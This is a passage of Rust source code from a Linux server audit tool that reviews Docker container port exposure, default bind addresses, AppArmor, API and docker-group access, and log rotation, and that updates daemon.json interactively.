    let running: Vec<&Container> = containers.iter().filter(|c| c.running).collect();
    let mut f = Vec::new();
    // `--bind local` moves the unaddressed ports of the default bridge (docker run) to 127.0.0.1; a container on a
    // network of its own (every compose project) keeps what that network was created with, so the fix is its compose
    // line. Offered only while "ip" isn't set, and when it would not take a web port or a port public on purpose
    // off the internet too: at once (docker run), or later, when a compose network is created again.
    let bind_safe = !bind.bridge && running.iter().all(|c| c.unpinned_public().is_empty());
    let (mut web, mut on_purpose, mut private) = (Vec::new(), Vec::new(), Vec::new());
    for c in &running {
        let mut all = c.exposure();
        let mut inside: Vec<String> = Vec::new();
        for p in c.reachable(Reach::Address) {
            let e = c.describe(p);
            match c.network_at(&p.host_ip) {
                // as good as public
                Network::Cloud(_) => all.push(e),
                network => inside.push(format!("{} on {} ({})", port_list(&[p]), p.host_ip, network.label())),
            }
        }
        if !inside.is_empty() {
            private.push(format!("{} {}", c.name, inside.join(" ")));
        }
        let flagged: Vec<ExposedPort> = all.iter().filter(|e| !e.exception && !e.web()).cloned().collect();
        let list = |keep: &dyn Fn(&ExposedPort) -> bool| {
            all.iter().filter(|e| keep(e)).map(|e| port_list(&[&e.binding])).collect::<Vec<_>>().join(" ")
        };
        let w = list(&|e| !e.exception && e.web());
        if !w.is_empty() {
            web.push(format!("{} {}", c.name, w));
        }
        let p = all.iter().filter(|e| e.exception).map(|e| with_note(&port_list(&[&e.binding]), &e.note)).collect::<Vec<_>>().join(" ");
        if !p.is_empty() {
            on_purpose.push(format!("{} {}", c.name, p));
        }
        let offer_bind = bind_safe && c.default_bridge() && c.service.is_empty() && !c.podman;
        for (i, group) in port_groups(flagged).iter().enumerate() {
            f.push(port_finding(c, group, containers, filtered.is_some(), offer_bind, i == 0));
        }
    }
    if !web.is_empty() {
        f.push(sys::info(format!("web ports open to everyone: {}", web.join(", "))));
    }
    if !on_purpose.is_empty() {
        f.push(sys::info(format!("public on purpose ({}): {}", EXCEPTION, on_purpose.join(", "))));
    }
    if !private.is_empty() {
        f.push(sys::info(format!("published on a private address, reachable from that network only: {}", private.join(", "))));
    }
    let own: Vec<String> =
        running.iter().filter(|c| !c.own_address.is_empty()).map(|c| format!("{} {}", c.name, c.own_address.join(" "))).collect();
    if !own.is_empty() {
        f.push(sys::info(format!(
            "with an address of its own in the server's network: {}: whoever reaches that address reaches every port the container \
             listens on, published or not, and no firewall of this server is in between",
            own.join(", ")
        )));
    }
    let quiet = !running.is_empty() && own.is_empty() && f.iter().all(|x| !x.is_open()) && running.iter().all(|c| c.exposed().is_empty());
    f.extend(pin_findings(containers, bind));
    if quiet {
        f.push(sys::ok("no container publishes a port on all interfaces"));
    }
    if let Some(n) = filtered
        && running.iter().any(|c| !c.exposed().is_empty())
    {
        f.push(sys::info(format!("DOCKER-USER has {} rule(s): check they block the ports above (sq can't evaluate them)", n)));
    }
    f
}

/// The ports the containers publish, and who can reach them.
fn review_ports(s: &DockerState, list: &[Container], f: &mut Vec<Finding>) {
    let running: Vec<&Container> = list.iter().filter(|c| c.running).collect();
    if s.engine == Engine::Rootless || (s.engine == Engine::Podman && s.iptables_off) {
        if running.iter().any(|c| !c.ports.is_empty()) {
            f.push(sys::info(
                "what these containers publish passes through the host firewall like any other port (sq linux firewall): an ordinary \
                 user's process can't write firewall rules",
            ));
        }
        return;
    }
    if s.iptables_off {
        f.push(sys::info(
            "Docker writes no firewall rules here (\"iptables\": false): what containers publish passes through the host \
             firewall like any other port (sq linux firewall), and containers reach the internet only through NAT rules you keep",
        ));
        return;
    }
    let all: Vec<Container> = list.iter().chain(&s.ingress).cloned().collect();
    f.extend(exposure_findings(&all, s.docker_user_rules, bind_defaults(s.effective().as_ref())));
    if s.mesh_unknown {
        f.push(sys::unchecked("ports of Swarm services on this worker node not checked: that needs root (run without --no-sudo)"));
    }
    // before Docker 28, a port bound to loopback could still be reached by routing to the container itself
    let loopback: Vec<String> =
        running.iter().filter(|c| c.ports.iter().any(|p| reach(&p.host_ip) == Reach::Local)).map(|c| c.name.clone()).collect();
    if s.engine != Engine::Podman && s.version.is_some_and(|v| v < LOOPBACK_FIX_SINCE) && !loopback.is_empty() {
        f.push(sys::info(format!(
            "{}: a port bound to 127.0.0.1 ({}) can still be reached by another machine on the same network segment, \
             which routes to the container itself; Docker 28 closes this. It matters when the server shares a network \
             with machines you don't control: upgrade Docker there",
            s.version_label(),
            loopback.join(", ")
        )));
    }
}

/// Defaults of the daemon that decide who gets in: AppArmor, the default bind, the API on TCP, the docker group.
fn review_defaults(s: &DockerState, f: &mut Vec<Finding>) {
    if s.host_apparmor && s.apparmor == Some(false) && s.engine == Engine::System {
        let how = if s.apparmor_parser {
            format!("Docker looks for AppArmor when it starts: {}", s.restart_cmd())
        } else {
            format!("Docker needs the apparmor package for it: {}, then {}", sys::apt_install_cmd(&["apparmor"]), s.restart_cmd())
        };
        let mut details = vec![color::gray(&how)];
        if let Some(facts) = s.restart_facts() {
            details.push(color::gray(&format!("a restart: {}", facts.effect())));
        }
        f.push(
            sys::warn(
                "apparmor-not-used",
                "Docker runs its containers without AppArmor, although this kernel has it on: a container that is taken over is \
                 held back by less",
            )
            .with_details(details),
        );
    }
    let bind = bind_defaults(s.effective().as_ref());
    match (bind.bridge, bind.networks) {
        _ if s.daemon_json_error.is_some() || s.engine == Engine::Rootless => {}
        (true, true) => f.push(s.in_effect(format!(
            "ports published without an address bind to {}: docker run, and compose networks created since (daemon.json)",
            LOCAL_BIND
        ))),
        // "ip" alone is what older sq versions wrote: it never reached compose projects
        (true, false) if s.network_opts() => {
            // what is set on the command line can't be completed in daemon.json
            let flag = s.dockerd.sets("ip").or(s.dockerd.sets("default-network-opts"));
            let finding = sys::warn(
                "bind-docker-run-only",
                format!(
                    "the default bind {} ({}) covers docker run only: compose projects still publish on all interfaces",
                    LOCAL_BIND,
                    s.dockerd.sets("ip").map_or("daemon.json \"ip\"".to_string(), DaemonFlag::describe)
                ),
            );
            let again = "a project picks it up when its network is created again: docker compose down, then docker compose up -d";
            let mut details = vec![
                color::gray(&format!("the update adds the same default for networks; {}", again)),
                color::gray(&format!("with it, {}", STAYS_NAMED)),
            ];
            let on_their_own: Vec<&Container> = s
                .containers
                .iter()
                .flatten()
                .filter(|c| c.running && c.compose.is_some() && !c.default_bound.is_empty() && !c.default_bridge())
                .collect();
            details.extend(before_down_and_up(&on_their_own, s.containers.as_deref().unwrap_or(&[])));
            f.push(match flag {
                Some(flag) => finding.with_details(vec![color::gray(&format!(
                    "add --default-network-opt=bridge={}={} where {} is",
                    NET_BIND_OPT,
                    LOCAL_BIND,
                    flag.describe()
                ))]),
                None => finding.with_details(details).with_fix(FIX_BIND),
            });
        }
        (true, false) => {
            let since = if s.pending_restart { ", from Docker's next restart on" } else { "" };
            f.push(sys::info(format!(
                "docker run -p binds to {} by default (daemon.json \"ip\"){}; {} has no such default for compose projects: write \
                 {}:<port>:<port> there",
                LOCAL_BIND,
                since,
                s.version_label(),
                LOCAL_BIND
            )));
        }
        (false, true) => f.push(s.in_effect(format!(
            "compose networks created from now on bind published ports to {} (daemon.json default-network-opts)",
            LOCAL_BIND
        ))),
        (false, false) => {}
    }

    for addr in &s.api_tcp {
        let host = addr.rsplit_once(':').map(|(h, _)| h).unwrap_or(addr);
        let key = format!("docker-api:{}", addr);
        match (reach(host), s.tls()) {
            (Reach::Local, _) => f.push(sys::info(format!("Docker API on tcp://{} (this host only)", addr))),
            (Reach::Everyone, true) => {
                f.push(sys::warn(key, format!("Docker API on tcp://{} (TLS client certificates): keep it firewalled", addr)));
            }
            (Reach::Address, true) => f.push(sys::info(format!("Docker API on tcp://{} (TLS client certificates)", addr))),
            (_, false) => {
                f.push(sys::fail(key, format!("Docker API on tcp://{} without TLS: anyone who reaches it is root on this host", addr)));
            }
        }
    }

    if !s.docker_group.is_empty() {
        // with sudoers unread nobody is known to lack sudo: the members are named, not accused
        let without_sudo: Vec<&String> = match &s.sudo_users {
            Some(sudo) => s.docker_group.iter().filter(|u| *u != "root" && !sudo.contains(u)).collect(),
            None => Vec::new(),
        };
        if without_sudo.is_empty() {
            f.push(sys::info(format!("docker group (root without a password): {}", s.docker_group.join(", "))));
        }
        for user in without_sudo {
            f.push(
                sys::warn(
                    format!("docker-group:{}", user),
                    format!("{} has no sudo, but can still become root through Docker (member of the docker group)", user),
                )
                .with_fix(&sys::sudo(&format!("gpasswd -d {} docker", user))),
            );
        }
    }
}

/// The other Dockers of this server: not the one `docker` talks to, so nothing below is about them.
fn others_row(s: &DockerState) -> Option<String> {
    let mut others = Vec::new();
    if let Some(place) = &s.elsewhere {
        others.push(format!("the Docker your docker command leads to ({})", place));
    }
    if s.system_too {
        others.push(format!("{} (run sq as root)", other_engine(s.engine)));
    }
    if !s.rootless_of.is_empty() {
        others.push(format!("rootless Docker of {} (run sq as that user)", s.rootless_of.join(", ")));
    }
    (!others.is_empty()).then(|| sys::row("not shown", others.join(", ")))
}

pub fn render_show(s: &DockerState) -> String {
    let mut lines = vec![format!("{} {}", color::bold_green("docker"), color::gray("container logs & exposure"))];
    if !s.installed {
        lines.push(sys::row("docker", color::gray("not installed")));
        lines.extend(others_row(s));
        return lines.join("\n");
    }
    if let Some(host) = &s.outside {
        lines.push(sys::row("docker", color::yellow(&format!("the Docker of the machine outside ({}): run sq there", host))));
        return lines.join("\n");
    }
    if s.client_only {
        lines.push(sys::row("docker", color::gray("only the docker command, no daemon")));
        lines.extend(others_row(s));
        return lines.join("\n");
    }
    let kind = match (s.engine, s.source) {
        (Engine::Snap, _) => " (snap)",
        (Engine::Rootless, _) => " (rootless)",
        (_, Source::Docker) => " (docker-ce)",
        (_, Source::Distribution) => " (from the distribution)",
        _ => "",
    };
    let name = if s.engine == Engine::Podman { "Podman" } else { "Docker" };
    let version =
        s.version.map(|(major, minor)| format!(" {}", color::gray(&format!("· {} {}.{}{}", name, major, minor, kind)))).unwrap_or_default();
    lines.push(sys::row(
        "service",
        if s.running { format!("{}{}", color::green("running"), version) } else { color::yellow("not running") },
    ));
    lines.extend(others_row(s));
    match &s.daemon_json_error {
        _ if s.engine == Engine::Podman => {
            lines.push(sys::row("settings", color::gray("Podman has no daemon.json: log limits are not shown")))
        }
        Some(e) => lines.push(sys::row("daemon.json", format!("{} {}", s.config(), color::red(e)))),
        None => {
            let cfg = s.log_config();
            lines.push(sys::row(
                "daemon.json",
                match (&s.daemon_json, s.pending_restart) {
                    _ if s.broken_config() => {
                        format!("{} {}", s.config(), color::red("(Docker does not start with it: sq linux docker review)"))
                    }
                    (Some(_), true) => format!("{} {}", s.config(), color::yellow("(changed after Docker started: not in effect yet)")),
                    (Some(_), false) => s.config().to_string(),
                    (None, _) if s.engine == Engine::System => color::gray("not present (defaults)"),
                    (None, _) => format!("{} {}", s.config(), color::gray("(not present: defaults)")),
                },
            ));
            // the socket and containerd are in every unit
            let usual = |f: &DaemonFlag| f.value.starts_with("fd://") || f.name == "containerd";
            let mut options: Vec<(&str, Vec<String>)> = Vec::new();
            for f in s.dockerd.next.iter().filter(|f| !usual(f)) {
                match options.iter_mut().find(|(from, _)| *from == f.from) {
                    Some((_, list)) => list.push(f.option()),
                    None => options.push((&f.from, vec![f.option()])),
                }
            }
            for (i, (from, list)) in options.iter().enumerate() {
                let label = if i == 0 { "options" } else { "" };
                lines.push(sys::row(label, format!("{} {}", list.join(" "), color::gray(&format!("({})", from)))));
            }
            lines.push(sys::row("log driver", cfg.driver.clone()));
            let default = |value: &str| color::gray(&format!("{} (default)", value));
            lines.push(sys::row(
                "max-size",
                match &cfg.max_size {
                    Some(size) => color::cyan(size),
                    None if cfg.driver == "local" => default(cfg.size()),
                    None => color::yellow(cfg.size()),
                },
            ));
            lines.push(sys::row("max-file", cfg.max_file.clone().unwrap_or_else(|| default(cfg.files()))));
        }
    }
    if let Some(list) = &s.containers
        && !list.is_empty()
    {
        lines.push(String::new());
        let rows: Vec<Vec<String>> = list
            .iter()
            .map(|c| {
                vec![
                    c.name.clone(),
                    c.driver.clone(),
                    c.max_size.clone().unwrap_or_else(|| if unlimited(c) { color::yellow("unlimited") } else { color::gray("-") }),
                    c.bytes.map(sys::format_size).unwrap_or_else(|| color::gray("?")),
                ]
            })
            .collect();
        lines.extend(sys::table(&["container", "driver", "max-size", "log size"], &rows));
    }
    lines.extend(render_images(s));
    lines.extend(render_exposure(s));
    lines.join("\n")
}

/// Each container's image and when it was built: yellow from 6 months on for a running container.
fn render_images(s: &DockerState) -> Vec<String> {
    let Some(list) = s.containers.as_ref().filter(|l| l.iter().any(|c| !c.image.is_empty())) else {
        return Vec::new();
    };
    let rows: Vec<Vec<String>> = list
        .iter()
        .map(|c| {
            let built = match c.image_built {
                Some(built) if s.now > 0 => {
                    let days = (s.now - built).max(0) / DAY;
                    let text = format!("{} ({} ago)", sys::format_date(built.div_euclid(DAY)), age_label(days));
                    if c.running && days >= IMAGE_OLD_DAYS { color::yellow(&text) } else { text }
                }
                _ => color::gray("?"),
            };
            let note = match (c.image_newer.is_some(), c.running) {
                (true, true) => color::yellow("a newer one is on this server"),
                (_, false) => color::gray("stopped"),
                _ => String::new(),
            };
            vec![c.name.clone(), short_image(&c.image), built, note]
        })
        .collect();
    let mut lines = vec![String::new()];
    lines.extend(sys::table(&["container", "image", "built", ""], &rows));
    lines
}

fn render_exposure(s: &DockerState) -> Vec<String> {
    let mut lines = vec![String::new()];
    if s.daemon_json_error.is_none() && s.engine != Engine::Podman {
        let networks = bind_defaults(s.effective().as_ref()).networks;
        lines.push(sys::row(
            "default bind",
            match s.default_bind() {
                Some(ip) if reach(&ip) == Reach::Local && networks => {
                    color::green(&format!("{} (this host only: docker run, and compose networks created since)", ip))
                }
                Some(ip) if reach(&ip) == Reach::Local => {
                    format!("{} {}", color::green(&ip), color::yellow("(docker run only; compose networks: all interfaces)"))
                }
                Some(ip) => ip,
                None if networks => {
                    format!("{} {}", color::yellow("all interfaces"), color::gray("(docker run; new compose networks: 127.0.0.1)"))
                }
                None => format!("{} {}", color::yellow("all interfaces"), color::gray("(daemon.json \"ip\" not set)")),
            },
        ));
    }
    if s.engine != Engine::Podman {
        lines.push(sys::row(
            "docker API",
            if s.api_tcp.is_empty() {
                color::gray("unix socket only")
            } else {
                s.api_tcp.iter().map(|a| format!("tcp://{}", a)).collect::<Vec<_>>().join(", ")
            },
        ));
    }
    if !s.docker_group.is_empty() {
        lines.push(sys::row("docker group", format!("{} {}", s.docker_group.join(", "), color::gray("(root without a password)"))));
    }
    // without AppArmor in the kernel there is nothing to say here: sq linux sysctl reports that
    match (s.apparmor, s.host_apparmor) {
        (Some(true), _) => lines.push(sys::row("AppArmor", color::green("containers are confined (profile docker-default)"))),
        // an ordinary user can't load a profile: rootless Podman never has one, whatever is installed
        (Some(false), true) if s.engine == Engine::Podman => {
            lines.push(sys::row("AppArmor", color::gray("not used by Podman without root")))
        }
        (Some(false), true) => lines.push(sys::row("AppArmor", color::yellow("not used by Docker, although the kernel has it on"))),
        _ => {}
    }
    if let Some(n) = s.docker_user_rules {
        lines.push(sys::row("DOCKER-USER", if n == 0 { color::gray("no rules") } else { format!("{} rule(s)", n) }));
    }

    let Some(list) = &s.containers else {
        return lines;
    };
    let mut rows: Vec<Vec<String>> = Vec::new();
    for c in list.iter().chain(&s.ingress).filter(|c| c.running) {
        let mut seen: Vec<(u16, &str)> = Vec::new();
        for p in &c.ports {
            if seen.contains(&(p.host_port, p.proto.as_str())) {
                continue;
            }
            seen.push((p.host_port, p.proto.as_str()));
            let addrs: Vec<&str> =
                c.ports.iter().filter(|q| q.host_port == p.host_port && q.proto == p.proto).map(|q| q.host_ip.as_str()).collect();
            let everyone = addrs.iter().any(|a| reach(a) == Reach::Everyone);
            let local = addrs.iter().all(|a| reach(a) == Reach::Local);
            let service = internal_service(p.container_port, p.host_port);
            let reach_label = match (everyone, local, service) {
                // without Docker's own rules, a published port is one more port behind the host firewall
                (true, _, _) if s.iptables_off => color::gray("whom the host firewall lets in"),
                (true, _, Some(svc)) => format!("{} {}", color::red("everyone"), color::gray(&format!("({})", svc))),
                (true, _, None) if WEB_PORTS.contains(&p.host_port) => "everyone".to_string(),
                (true, _, None) => color::yellow("everyone"),
                (false, true, _) => color::gray("this host"),
                (false, false, _) => match c.network_at(addrs.iter().find(|a| reach(a) == Reach::Address).unwrap_or(&"")) {
                    network @ Network::Cloud(_) => color::yellow(network.label()),
                    network => network.label().to_string(),
                },
            };
            let inside = if p.container_port == 0 { "?".to_string() } else { p.container_port.to_string() };
            // Podman leaves the address out when it is every address
            let shown: Vec<&str> = addrs.iter().map(|a| if a.is_empty() { "all" } else { a }).collect();
            rows.push(vec![c.name.clone(), format!("{} → {}/{}", p.host_port, inside, p.proto), shown.join(", "), reach_label]);
        }
    }
    if !rows.is_empty() {
        lines.push(String::new());
        lines.extend(sys::table(&["container", "published", "address", "reachable by"], &rows));
    }
    let notes: Vec<String> = list
        .iter()
        .filter(|c| c.running)
        .filter_map(|c| {
            let mut n = Vec::new();
            if c.privileged {
                n.push("privileged".to_string());
            }
            if !c.caps.is_empty() {
                n.push(format!("cap_add {}", c.caps.join(",")));
            }
            if c.commands_docker() {
                n.push("docker socket".to_string());
            }
            for m in c.mounts.iter().filter(|m| m.kind == "bind" && !m.source.ends_with("docker.sock")) {
                if let Some(path) = host_power(&m.source).filter(|p| m.rw || holds_secrets(p)) {
                    n.push(format!("{} {}", if m.rw { "writes" } else { "reads" }, path));
                }
            }
            if c.host_network {
                n.push("host network".to_string());
            }
            if c.host_pid {
                n.push("host pid".to_string());
            }
            (!n.is_empty()).then(|| format!("{} ({})", c.name, n.join(", ")))
        })
        .collect();
    if !notes.is_empty() {
        lines.push(String::new());
        lines.push(sys::row("host access", notes.join(", ")));
    }
    lines
}

/// Review entry used by `sq linux review` (all topics).
pub fn collect_review() -> Vec<Finding> {
    review(&load_state())
}

// ---------------------------------------------------------------------------------------------------------------------
// Actions
// ---------------------------------------------------------------------------------------------------------------------

pub fn run(args: &[String]) {
    match args.first().map(String::as_str) {
        None => run_show(&[]),
        Some("-h" | "--help" | "help") => print_help(),
        Some("show") => run_show(&args[1..]),
        Some("review") => run_review(&args[1..]),
        Some("update") => run_update(&args[1..]),
        Some("clean") => run_clean(&args[1..]),
        // options without an action belong to the default one: `sq linux docker --no-sudo`
        Some(a) if a.starts_with('-') => run_show(args),
        Some(other) => sys::unknown_action(CMD, other),
    }
}

fn run_show(args: &[String]) {
    let opts = sys::parse_or_exit(CMD, args, &[], &["--no-sudo"]);
    if opts.help {
        return print_help();
    }
    sys::require_linux(false);
    sys::prepare_root_reads(opts.has("--no-sudo"));
    util::print(render_show(&load_state()));
}

fn run_review(args: &[String]) {
    let opts = sys::parse_or_exit(CMD, args, &[], sys::REVIEW_FLAGS);
    if opts.help {
        return print_help();
    }
    sys::require_linux(false);
    sys::prepare_root_reads(opts.has("--no-sudo"));
    sys::finish_topic_review("docker", collect_review(), &opts);
}

/// docker log sizes use lowercase units (`10m`); prompts use sq's size format (`10M`).
fn to_prompt_size(v: &str) -> String {
    sys::normalize_size_input(v.trim_end_matches(['b', 'B'])).unwrap_or_else(|_| DEFAULT_MAX_SIZE.to_string())
}

/// `name port port` for the running containers that publish ports to everyone without an address: those on the default
/// bridge (`docker run`), or those on a network of their own (compose projects). Ports meant to be public (web, or
/// marked `sq-firewall-exception`) are left out: they are the ones to give an address, not to make private.
fn default_published(containers: &[Container], default_bridge: bool) -> Vec<String> {
    containers
        .iter()
        .filter(|c| c.running && !c.host_network && c.service.is_empty() && c.default_bridge() == default_bridge)
        .filter_map(|c| {
            let ports: Vec<PortBinding> = c
                .exposure()
                .into_iter()
                .filter(|e| !(e.exception || e.web()) && c.default_bound.contains(&e.binding.host_port))
                .map(|e| e.binding)
                .collect();
            (!ports.is_empty()).then(|| format!("{} {}", c.name, port_list(&ports.iter().collect::<Vec<_>>())))
        })
        .collect()
}

/// `name port (service)` for the running containers whose ports follow the default bind and sit on loopback now: with
/// the default back at every interface they open to everyone, when the container next starts (`docker run`) or when
/// its network is next created (compose).
fn default_private(containers: &[Container]) -> Vec<String> {
    containers
        .iter()
        .filter(|c| c.running && !c.host_network && c.service.is_empty())
        .filter_map(|c| {
            let ports: Vec<String> = c
                .ports
                .iter()
                .filter(|p| reach(&p.host_ip) == Reach::Local && c.default_bound.contains(&p.host_port))
                .map(|p| match internal_service(p.container_port, p.host_port) {
                    Some(service) => format!("{} ({})", port_list(&[p]), service),
                    None => port_list(&[p]),
                })
                .collect();
            (!ports.is_empty()).then(|| format!("{} {}", c.name, ports.join(" ")))
        })
        .collect()
}

/// `name port: where to write the address` for the ports that are meant to be public but follow the default bind:
/// those of `docker run` containers, and with `networks` (Docker 24+) those of compose projects.
fn public_unpinned(containers: &[Container], networks: bool) -> Vec<String> {
    containers
        .iter()
        .filter(|c| c.running && !c.host_network && c.service.is_empty() && (c.default_bridge() || networks))
        .flat_map(|c| {
            c.unpinned_public()
                .into_iter()
                .map(|e| format!("{} {}: {}", c.name, port_list(&[&e.binding]), pin_advice(c, &e)))
                .collect::<Vec<_>>()
        })
        .collect()
}

/// daemon.json as the update leaves it: the answers merged into what is there. Docker does not start when a setting is
/// in the file and on dockerd's command line, so what is given there never goes into the file, and one of sq's own
/// settings that is in both is taken out of it (returned second). `Err`: another setting is in both, which sq leaves
/// to you. `bind` is `None` when nobody was asked: the address settings stay as they are.
pub fn new_config(
    doc: Option<&Value>,
    dockerd: &Dockerd,
    limits: Option<(&str, &str)>,
    bind: Option<&str>,
    networks: bool,
) -> Result<(Value, Vec<DaemonFlag>), String> {
    let mut root = match doc {
        Some(Value::Object(m)) => m.clone(),
        Some(_) => return Err("it is not a JSON object".to_string()),
        None => Map::new(),
    };
    let both: Vec<DaemonFlag> = conflicts(doc, &dockerd.next).into_iter().cloned().collect();
    if let Some(f) = both.iter().find(|f| !OUR_KEYS.contains(&f.key.as_str())) {
        return Err(format!(
            "it sets \"{}\", and so does {}: Docker does not start with both. Take it out of one of them first",
            f.key,
            f.describe()
        ));
    }
    for f in &both {
        root.remove(&f.key);
    }
    let mut new = Value::Object(root);
    if let Some((max_size, max_file)) = limits
        && dockerd.sets("log-opts").is_none()
    {
        new = merge_log_opts(Some(&new), max_size, max_file)?;
    }
    if let Some(bind) = bind
        && dockerd.sets("ip").is_none()
    {
        set_default_bind(&mut new, bind, networks && dockerd.sets("default-network-opts").is_none());
    }
    Ok((new, both))
}

/// `-y` answers every question with its default, except the one about the default bind: `all`, the default where no
/// `"ip"` is set, would take away an address that keeps ports private (`default-network-opts`). Without an answer sq
/// doesn't touch those settings.
fn keeps_bind(opts: &sys::ActionArgs) -> bool {
    opts.yes && opts.value("--bind").is_none()
}

/// `update` and `clean` change the Docker of this server: is there one? And whoever types `docker` to another one is told.
fn require_docker(s: &DockerState) {
    if !s.installed || s.client_only {
        util::fail("Docker is not installed here: nothing to do");
    }
    if let Some(host) = &s.outside {
        util::fail(&format!("the docker command here talks to the Docker of the machine outside ({}): run this there", host));
    }
    elsewhere_lines().iter().for_each(|l| println!("{}", l));
}

fn warning(text: &str) -> Vec<String> {
    sys::bullet(0, &color::yellow("⚠"), text)
}

/// What a default bind of every interface does to the ports that are private only through the default (`default_private`).
fn opens(ports: &[String]) -> String {
    format!(
        "these ports are on {} only through the default bind, and open to everyone (Docker's ports aren't filtered by ufw) when \
         their container next starts or its compose network is created again: {}. Publish the ones that must stay private with an \
         address first, e.g. -p 127.0.0.1:6379:6379",
        LOCAL_BIND,
        ports.join(", ")
    )
}

/// What a default bind of this server only does to the ports that are public without an address (`default_published`).
fn closes(ports: &[String]) -> String {
    format!(
        "when they restart, these ports become reachable from this host only: {}. Publish the ones the internet needs with an \
         address first, e.g. -p 0.0.0.0:8080:80",
        ports.join(", ")
    )
}

fn run_update(args: &[String]) {
    let opts = sys::parse_or_exit(CMD, args, &["--max-size", "--max-file", "--bind", "--restart"], &[]);
    if opts.help {
        return print_help();
    }
    let real = sys::require_linux(opts.dry_run);
    let state = if real {
        sys::prepare_root_reads(false);
        let s = load_state();
        require_docker(&s);
        if s.engine == Engine::Podman {
            util::fail("the docker command here is Podman, which has no daemon.json: its limits are in containers.conf (log_size_max)");
        }
        match &s.daemon_json_error {
            Some(e) if e == UNREADABLE => util::fail(&format!("{} needs root to read: use sudo, or run this as root", s.config())),
            Some(e) => util::fail(&format!("{} is {}: fix it first", s.config(), e)),
            None => {}
        }
        if s.engine == Engine::System && !s.dockerd.known {
            util::fail(
                "Docker is stopped, and its options can't be seen (docker.service runs a script, or there is no unit). One that daemon.json \
                 sets too would keep Docker from starting: start Docker first, then run this again",
            );
        }
        s
    } else {
        // macOS preview: a current Docker
        DockerState { installed: true, version: Some(NETWORK_OPTS_SINCE), ..Default::default() }
    };
    let path = state.config().to_string();

    let cfg = state.log_config();
    // max-size / max-file exist for json-file and local only; the default bind is asked whatever the log driver
    let rotating = state.rotating_driver();
    if rotating {
        println!("{}  log driver {} · max-size {} · max-file {}", color::bold_green("docker"), cfg.driver, cfg.size(), cfg.files());
    } else {
        println!(
            "{}  log driver {} {}",
            color::bold_green("docker"),
            cfg.driver,
            color::gray("(max-size / max-file only exist for json-file and local: not asked)")
        );
    }

    // what dockerd gets on its command line can't be in the file too: it is changed where it is set
    let fixed = |key: &str, what: &str, flags: &[&str]| -> bool {
        let Some(f) = state.dockerd.sets(key) else {
            return false;
        };
        if let Some(given) = flags.iter().find(|flag| opts.value(flag).is_some()) {
            util::fail(&format!(
                "{} can't be set here: Docker gets {}, and does not start when daemon.json sets \"{}\" too. Change it there",
                given,
                f.describe(),
                key
            ));
        }
        println!(
            "{} {} set with {}: change it there, Docker does not start when daemon.json has it too",
            color::gray("·"),
            what,
            f.describe()
        );
        true
    };
    let ask_limits = rotating && !fixed("log-opts", "log limits", &["--max-size", "--max-file"]);

    // a specific address (not loopback) in "ip" was set on purpose: keep it, don't offer all/local
    let current_bind = state.default_bind();
    let bind_now = bind_defaults(state.effective().as_ref());
    let networks = state.network_opts() && !fixed("default-network-opts", "the default address of new networks is", &[]);
    let mut ask_bind = !fixed("ip", "default bind", &["--bind"]);
    let chosen = |ip: &&str| reach(ip) != Reach::Local && !matches!(bare_ip(ip), ALL_BIND | "::");
    if let Some(ip) = current_bind.as_deref().filter(|ip| ask_bind && chosen(ip)) {
        println!("{} default bind {} (daemon.json \"ip\") kept as it is", color::gray("·"), ip);
        ask_bind = false;
    }
    let mut keys = Vec::new();
    if ask_limits {
        keys.extend(["--max-size", "--max-file"]);
    }
    if ask_bind {
        keys.push("--bind");
    }
    if state.engine == Engine::System {
        keys.push("--restart");
    }
    sys::begin_questions(&opts, &keys);
    // `local` rotates by itself, with more room than json-file gets here
    let local = cfg.driver == "local";
    let limits = if ask_limits {
        let Some(max_size) = sys::resolve_value(
            &opts,
            &PromptSpec {
                flag: "--max-size",
                label: "max-size",
                about: "start a new log file when a container's log reaches this size (applies to containers created after it)",
                hint: "10M, 50M, 100M",
                default: match &cfg.max_size {
                    Some(size) => to_prompt_size(size),
                    None if local => to_prompt_size(cfg.size()),
                    None => DEFAULT_MAX_SIZE.into(),
                },
                kind: ValueKind::Size,
                optional: false,
                now: if real { cfg.size().to_string() } else { String::new() },
                why: if local {
                    "the driver local rotates by itself; this is the room each container gets"
                } else {
                    "without a limit, json-file logs grow forever and a chatty container fills the disk"
                },
                breaks: "docker logs shows less history",
                advice: "10M-50M",
                ask: "rotate container logs at?",
            },
        ) else {
            return sys::cancelled();
        };
        let fewest = cfg.fewest_files();
        let enough = |files: &String| files.parse::<u32>().is_ok_and(|n| n >= fewest);
        let Some(max_file) = sys::resolve_value(
            &opts,
            &PromptSpec {
                flag: "--max-file",
                label: "max-file",
                about: "log files kept per container: each takes at most max-size × max-file of disk",
                hint: "3, 5",
                default: match &cfg.max_file {
                    Some(files) if enough(files) => files.clone(),
                    None if local => cfg.files().to_string(),
                    _ => DEFAULT_MAX_FILE.into(),
                },
                kind: ValueKind::Int(fewest, 100),
                optional: false,
                now: if real { cfg.files().to_string() } else { String::new() },
                why: if fewest > 1 {
                    "a few files keep some history after a rotation; with fewer than 2, no new container starts, because this Docker \
                     packs the old ones"
                } else {
                    "a few files keep some history after a rotation"
                },
                breaks: "nothing; more files use more disk",
                advice: "3",
                ask: "log files to keep per container?",
            },
        ) else {
            return sys::cancelled();
        };
        Some((max_size, max_file))
    } else {
        None
    };

    // Ports published without an address that are public now. On the default bridge (docker run) they follow "ip" at
    // the container's next start; on a network of their own (compose) they keep what that network was created with.
    let containers: &[Container] = state.containers.as_deref().unwrap_or(&[]);
    let affected = default_published(containers, true);
    let opening = default_private(containers);
    let own_net = default_published(containers, false);
    let pin = public_unpinned(containers, networks);
    let own_net_fix = if networks {
        "their network exists already: docker compose down, then up -d (named volumes stay; data in volumes without a name and files \
         written inside the containers don't, and each service gets the newest image that is here), or write \
         127.0.0.1:<port>:<port> in the compose file"
    } else {
        "write 127.0.0.1:<port>:<port> in their compose file"
    };
    let bind_about = if networks {
        "the address for ports published without one: docker run -p 8080:80 from the container's next start, compose \
         (- 8080:80) for projects whose network is created after the restart"
            .to_string()
    } else {
        format!(
            "the address for ports published without one: docker run -p 8080:80 from the container's next start. Not compose: \
             {} has no such default for the networks it creates",
            state.version_label()
        )
    };
    let mut bind_breaks = if affected.is_empty() {
        "local: a port published without an address is reachable from this server only (docker run publishes none to everyone now)"
            .to_string()
    } else {
        format!(
            "local: at their next start, these ports become reachable from this server only: {} \
             (publish the public ones as \"0.0.0.0:443:443\" first)",
            affected.join(", ")
        )
    };
    if !own_net.is_empty() {
        bind_breaks.push_str(&format!(". Not changed by it: {} ({})", own_net.join(", "), own_net_fix));
    }
    if !pin.is_empty() {
